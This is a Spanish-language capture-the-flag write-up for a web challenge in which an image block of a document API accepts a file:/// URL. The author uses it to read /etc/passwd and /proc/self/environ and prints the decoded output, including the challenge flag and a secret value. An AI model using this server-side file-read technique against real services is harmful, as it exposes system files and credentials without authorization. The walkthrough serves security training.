---
layout: challenge
title: "Day 21 · La imprenta del Polo Norte"
date: 2026-12-21
category: web
difficulty: medium
tags: ["ssrf", "arbitrary-file-read"]
---

---

Vamos a ver la aplicación web:

![](/assets/images/competitions/calendario-adviento-securo-2026/dia21/1.png)

Vemos que se trata de una API para montar documentos. Leyendo la documentación podemos ver lo siguiente:

![](/assets/images/competitions/calendario-adviento-securo-2026/dia21/2.png)

Vemos un tipo de bloque de imagen donde podemos indicar un origen y dar una URL. La aplicación nos comenta que todo origen detectado en apuntando al `localhost` serán rechazadas. 

Antes de explotar este endpoint vamos a estudiar el flujo que debemos seguir *(dado por la aplicación)* para poder crear y modificar un documento.

## API Review

### Authentication

Para poder autenticarnos en cada solicitud de la API nos indican que al crearnos un documento nos darán el `id` del documento y el **`token`** qué nos permitirá añadir nuevos bloques en el documento o leer el propio documento. Para que la API sepa que tenemos el `token` en cada solicitud debemos de añadir la siguiente cabecera:

```
X-Token: <token>
```

### Create document

Para poder crearnos un documento deberemos realizar una solicitud por el método `POST` al endpoint `/api/documentos` con el siguiente cuerpo de solicitud en JSON:

```json
{"id":"t","token":"t"}
```

### Create blocks in a document

Para crear bloques en nuestro documento podremos enviar una solicitud por el método `POST` al endpoint `/api/documents/<id>/bloques` con el siguiente contenido en el cuerpo de la solicitud en JSON:

<aside>
💡

Recuerda también que cada solicitud debemos de indicar encabezado `X-Token` con el token devuelvo cuando creamos el documento.

</aside>

<aside>
💡

`id` debemos de poner el valor devuelto cuando creamos el documento.

</aside>

```json
{"tipo": "imagen", "nombre": "membrete.png","origen": "http://lab-2564/activos/membrete.png"}
```

### Read the document block

Para leer el documento de un bloque podremos enviar una solicitud por el método `GET` al endpoint `/api/documentos/<id>` y esto devolverá un JSON con los bloques creados.

<aside>
💡

Recuerda también que cada solicitud debemos de indicar encabezado `X-Token` con el token devuelvo cuando creamos el documento.

</aside>

Sabiendo toda esta información vamos a probarlo:

Vamos a crear un documento, meter cualquier contenido y leerlo:

1. Crear documento:

![](/assets/images/competitions/calendario-adviento-securo-2026/dia21/3.png)

2. Meter bloque de contenido al documento:

![](/assets/images/competitions/calendario-adviento-securo-2026/dia21/4.png)

3. Leer bloque de un documento:

![](/assets/images/competitions/calendario-adviento-securo-2026/dia21/5.png)

Vemos que en el campo `datos` devuelve `base64` pero que si lo descodificamos veremos los metadatos de la imagen. En este caso es interesante intentar leer archivos internos mediante el esquema de URI `file:///` , vamos a probarlo:

![](/assets/images/competitions/calendario-adviento-securo-2026/dia21/6.png)

Vemos que no lo ha bloqueado, eso es buena señal. Vamos a leer el documento:

![](/assets/images/competitions/calendario-adviento-securo-2026/dia21/7.png)

Podemos ver que el nuevo bloque creado contiene datos, vamos a descodificarlo:

```bash
┌──(kali㉿kali)-[~/Desktop/securo]
└─$ echo cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaApkYWVtb246eDoxOjE6ZGFlbW9uOi91c3Ivc2JpbjovdXNyL3NiaW4vbm9sb2dpbgpiaW46eDoyOjI6YmluOi9iaW46L3Vzci9zYmluL25vbG9naW4Kc3lzOng6MzozOnN5czovZGV2Oi91c3Ivc2Jpbi9ub2xvZ2luCnN5bmM6eDo0OjY1NTM0OnN5bmM6L2JpbjovYmluL3N5bmMKZ2FtZXM6eDo1OjYwOmdhbWVzOi91c3IvZ2FtZXM6L3Vzci9zYmluL25vbG9naW4KbWFuOng6NjoxMjptYW46L3Zhci9jYWNoZS9tYW46L3Vzci9zYmluL25vbG9naW4KbHA6eDo3Ojc6bHA6L3Zhci9zcG9vbC9scGQ6L3Vzci9zYmluL25vbG9naW4KbWFpbDp4Ojg6ODptYWlsOi92YXIvbWFpbDovdXNyL3NiaW4vbm9sb2dpbgpuZXdzOng6OTo5Om5ld3M6L3Zhci9zcG9vbC9uZXdzOi91c3Ivc2Jpbi9ub2xvZ2luCnV1Y3A6eDoxMDoxMDp1dWNwOi92YXIvc3Bvb2wvdXVjcDovdXNyL3NiaW4vbm9sb2dpbgpwcm94eTp4OjEzOjEzOnByb3h5Oi9iaW46L3Vzci9zYmluL25vbG9naW4Kd3d3LWRhdGE6eDozMzozMzp3d3ctZGF0YTovdmFyL3d3dzovdXNyL3NiaW4vbm9sb2dpbgpiYWNrdXA6eDozNDozNDpiYWNrdXA6L3Zhci9iYWNrdXBzOi91c3Ivc2Jpbi9ub2xvZ2luCmxpc3Q6eDozODozODpNYWlsaW5nIExpc3QgTWFuYWdlcjovdmFyL2xpc3Q6L3Vzci9zYmluL25vbG9naW4KaXJjOng6Mzk6Mzk6aXJjZDovcnVuL2lyY2Q6L3Vzci9zYmluL25vbG9naW4KX2FwdDp4OjQyOjY1NTM0Ojovbm9uZXhpc3RlbnQ6L3Vzci9zYmluL25vbG9naW4Kbm9ib2R5Ong6NjU1MzQ6NjU1MzQ6bm9ib2R5Oi9ub25leGlzdGVudDovdXNyL3NiaW4vbm9sb2dpbgpzeXN0ZW1kLW5ldHdvcms6eDo5OTg6OTk4OnN5c3RlbWQgTmV0d29yayBNYW5hZ2VtZW50Oi86L3Vzci9zYmluL25vbG9naW4KZGhjcGNkOng6MTAwOjY1NTM0OkRIQ1AgQ2xpZW50IERhZW1vbjovdXNyL2xpYi9kaGNwY2Q6L2Jpbi9mYWxzZQpzc2hkOng6OTkxOjY1NTM0OnNzaGQgdXNlcjovcnVuL3NzaGQ6L3Vzci9zYmluL25vbG9naW4KcG9zdGZpeDp4OjEwMToxMDM6UG9zdGZpeCBNVEE6L3Zhci9zcG9vbC9wb3N0Zml4Oi91c3Ivc2Jpbi9ub2xvZ2luCnN5c3RlbWQtdGltZXN5bmM6eDo5OTA6OTkwOnN5c3RlbWQgVGltZSBTeW5jaHJvbml6YXRpb246LzovdXNyL3NiaW4vbm9sb2dpbgptZXNzYWdlYnVzOng6OTg5Ojk4OTpTeXN0ZW0gTWVzc2FnZSBCdXM6L25vbmV4aXN0ZW50Oi91c3Ivc2Jpbi9ub2xvZ2luCnZlbGx1bTp4Ojk5OTo5OTE6Oi9vcHQvdmVsbHVtOi91c3Ivc2Jpbi9ub2xvZ2luCg== | base64 -d
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
dhcpcd:x:100:65534:DHCP Client Daemon:/usr/lib/dhcpcd:/bin/false
sshd:x:991:65534:sshd user:/run/sshd:/usr/sbin/nologin
postfix:x:101:103:Postfix MTA:/var/spool/postfix:/usr/sbin/nologin
systemd-timesync:x:990:990:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:989:989:System Message Bus:/nonexistent:/usr/sbin/nologin
vellum:x:999:991::/opt/vellum:/usr/sbin/nologin
```

Tenemos lectura interna de archivos, vamos a leer el archivo `/proc/self/environ` que contiene las variables de sesión del usuario actual *(en este caso del que esté corriendo la aplicación web en el servidor)*:

![](/assets/images/competitions/calendario-adviento-securo-2026/dia21/8.png)

![](/assets/images/competitions/calendario-adviento-securo-2026/dia21/9.png)

Vamos a descodificarlo:

```bash
┌──(kali㉿kali)-[~/Desktop/securo]
└─$ echo TEFORz1DAFBBVEg9L3Vzci9sb2NhbC9zYmluOi91c3IvbG9jYWwvYmluOi91c3Ivc2JpbjovdXNyL2JpbgBVU0VSPXZlbGx1bQBMT0dOQU1FPXZlbGx1bQBIT01FPS9vcHQvdmVsbHVtAElOVk9DQVRJT05fSUQ9Y2IwZjA5NjdiNzI5NGQ1MWE1MzRhYzhiYTBjNTdmMzMASk9VUk5BTF9TVFJFQU09MTA6MjA0MTk3NzAxAFJVTlRJTUVfRElSRUNUT1JZPS9ydW4vdmVsbHVtAFNZU1RFTURfRVhFQ19QSUQ9OTkATUVNT1JZX1BSRVNTVVJFX1dBVENIPS9zeXMvZnMvY2dyb3VwL3N5c3RlbS5zbGljZS92ZWxsdW0uc2VydmljZS9tZW1vcnkucHJlc3N1cmUATUVNT1JZX1BSRVNTVVJFX1dSSVRFPWMyOXRaU0F5TURBd01EQWdNakF3TURBd01BQT0AUFlUSE9ORE9OVFdSSVRFQllURUNPREU9MQBWRUxMVU1fU1RPUkU9L3J1bi92ZWxsdW0AVkVMTFVNX0xJQ0VOQ0lBPVNFQ1VSMHsxZDNlYmFjOTQ5YTIwY2E5NDhkNDZlMTczMzhmMTY5N30AVkVMTFVNX1NFQ1JFVD1rZWY1b3V3bGdlcGhlbGxpNWFyOGIA | base64 -d
LANG=CPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/binUSER=vellumLOGNAME=vellumHOME=/opt/vellumINVOCATION_ID=cb0f0967b7294d51a534ac8ba0c57f33JOURNAL_STREAM=10:204197701RUNTIME_DIRECTORY=/run/vellumSYSTEMD_EXEC_PID=99MEMORY_PRESSURE_WATCH=/sys/fs/cgroup/system.slice/vellum.service/memory.pressureMEMORY_PRESSURE_WRITE=c29tZSAyMDAwMDAgMjAwMDAwMAA=PYTHONDONTWRITEBYTECODE=1VELLUM_STORE=/run/vellumVELLUM_LICENCIA=SECUR0{1d3ebac949a20ca948d46e17338f1697}VELLUM_SECRET=kef5ouwlgephelli5ar8b 
```

---